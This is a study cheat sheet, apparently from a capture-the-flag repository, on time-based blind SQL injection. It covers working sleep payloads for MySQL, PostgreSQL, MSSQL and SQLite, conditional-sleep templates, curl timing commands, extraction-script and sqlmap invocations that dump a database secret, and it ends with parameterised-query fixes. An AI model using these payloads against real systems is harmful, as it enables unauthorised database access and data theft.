# Time-based blind SQLi (nothing changes except how long it takes)

**Signs**: the response is identical whatever you send ("Thanks for your note!"), no errors, no
true/false difference — but making the DB sleep makes the response slower. Hint "every note gets
the same thanks; sometimes it takes longer; measure the silence".

**Idea**: same yes/no questions as [boolean-blind](boolean-blind.md), but the answer is **"did it
sleep?"**: `IF(COND, SLEEP(1), 0)`. Slow by hand → script after step 2.

Measure the time of a request:
```bash
curl -s -o /dev/null -w '%{time_total}\n' "$T/search?q=x"
curl -s -o /dev/null -w '%{time_total}\n' --data-urlencode "name=x' AND SLEEP(2)-- -" -d 'message=hi' $T/
```
(F12 → Network also shows the time of each request.)

---

## Step 1 — make it sleep (find DBMS + context at the same time)

Try each until one response is ~2 s slower than normal:

| DBMS | WHERE context | INSERT `VALUES('<you>', …)` context |
|---|---|---|
| MySQL/MariaDB | `x' AND SLEEP(2)-- -` · `x' OR SLEEP(2)-- -` · numeric `1 AND SLEEP(2)` | `x', (SELECT SLEEP(2)))-- -` |
| PostgreSQL | `x' AND 1=(SELECT 1 FROM pg_sleep(2))--` · `x'; SELECT pg_sleep(2)--` | `x', (SELECT 1 FROM pg_sleep(2)))--` |
| MSSQL | `x'; WAITFOR DELAY '0:0:2'--` | `x', 1); WAITFOR DELAY '0:0:2'--` |
| SQLite (no sleep: burn CPU) | `x' AND 1=randomblob(300000000)--` · `x' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(300000000/2))))--` | `x', randomblob(300000000))--` |

| You see | Means → next |
|---|---|
| the response is ~2 s slower, every time | **found the DBMS and the context** → step 2 |
| the response is fast | wrong DBMS/context: try the next row/column, `"` instead of `'`, `OR` instead of `AND` (AND with a row that doesn't match never runs the SLEEP!) |
| 500 / error page fast | syntax wrong (unclosed `)` in INSERT, missing comment): see [insert-update](insert-update.md) |
| it waits **much** longer than 2 s (2 s × number of rows) | `OR SLEEP` ran once per row: fine, just use a smaller delay |

## Step 2 — turn it into a yes/no question

Replace the sleep with a conditional sleep. **COND** = your question.

| DBMS | Template |
|---|---|
| MySQL/MariaDB WHERE | `x' AND IF((COND),SLEEP(1),0)-- -` (if the row `x` doesn't exist use `OR`) |
| MySQL/MariaDB INSERT | `x', (SELECT IF((COND),SLEEP(1),0)))-- -` |
| PostgreSQL | `x' AND (SELECT CASE WHEN (COND) THEN pg_sleep(1) ELSE pg_sleep(0) END) IS NOT NULL--` |
| MSSQL | `x'; IF (COND) WAITFOR DELAY '0:0:1'--` |
| SQLite | `x' AND 1=(CASE WHEN (COND) THEN randomblob(300000000) ELSE 1 END)--` |

**Test it:**

| COND | Must be |
|---|---|
| `1=1` | slow |
| `1=2` | fast |

If both are slow/fast → the template is wrong, not your query.

## Step 3 — walk the schema (each output → next `--query`)

The questions are exactly those of [boolean-blind step 2–3](boolean-blind.md#step-2--which-dbms-one-question-each)
(char code of position p > mid). Let the script binary-search:

```bash
# a) tables → "guestbook,vault" → T
python scripts/sqli/blind_time.py "$T/" --post "name={}&message=hi" \
  --template "x', (SELECT IF(({cond}),SLEEP(0.6),0)))-- -" --dbms mysql --delay 0.6 \
  --query "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
# b) columns of T → "id,secret" → C
  ... --query "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='vault'"
# c) the data → flag{…}
  ... --query "SELECT secret FROM vault LIMIT 1"
```
GET parameter instead: `python scripts/sqli/blind_time.py "$T/search?q={}" --template "x' OR IF(({cond}),SLEEP(0.6),0)-- -" …`.
JSON/GraphQL body: `--json '{"name":"{}","message":"hi"}'`.

What the script prints first:
```
[i] false~0.041s true~0.648s threshold=0.341s (min-sampling)
```
`true` must be ≈ `false + delay`. If it says `[!] no timing difference` → step 2's test failed;
fix the template or raise `--delay`.

**Tips**
- Delay 0.5–1 s is enough; bigger = slower extraction. Network jitter? raise `--delay`; the script
  takes the *minimum* of repeated timings (jitter only ever adds time) and re-checks borderline ones.
- A 40-char flag ≈ 40 × 8 requests ≈ 1–3 minutes. Read short things first (table names) to check
  the setup before the long secret.
- Stacked queries (`; SELECT SLEEP`) usually do **not** run with MySQL/SQLite drivers (one statement
  per call) — keep the condition inside the original statement. They do work on MSSQL and often Postgres.

sqlmap: `sqlmap -u "$T/" --data "name=x&message=hi" -p name --technique=T --time-sec 1 --dbms mysql --dump`

Seen in: `sqli6` (Guestbook, MariaDB INSERT, `SLEEP(0.5)`, `vault.secret`), `wordpress` (time-based
oracle inside the wp2shell chain).

## Why it happens
The program builds the SQL **text** by gluing user input into it, so the database parses
part of the input as SQL code. The quote/number you send ends the "data" part early and the rest
is executed. The response is always the same, but the database still **runs** your expression; if
it contains `SLEEP` only when a condition is true, the response time answers the question.
```python
db.execute(f"INSERT INTO notes (name, message) VALUES ('{name}', '{msg}')")
return "Thanks for your note!"               # name = "x', (SELECT IF((cond),SLEEP(1),0)))-- -"
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Same response for everything is not a defence; time still leaks. Parameters are the fix.

**Explain it (exam)**: "Time-based blind SQL injection (CWE-89) in the INSERT of the guestbook:
`IF(condition, SLEEP(1), 0)` inside VALUES makes the response slower when the condition is true;
binary search on `ASCII(SUBSTRING(secret,p,1))` reads the secret. Fix: parameterised INSERT."
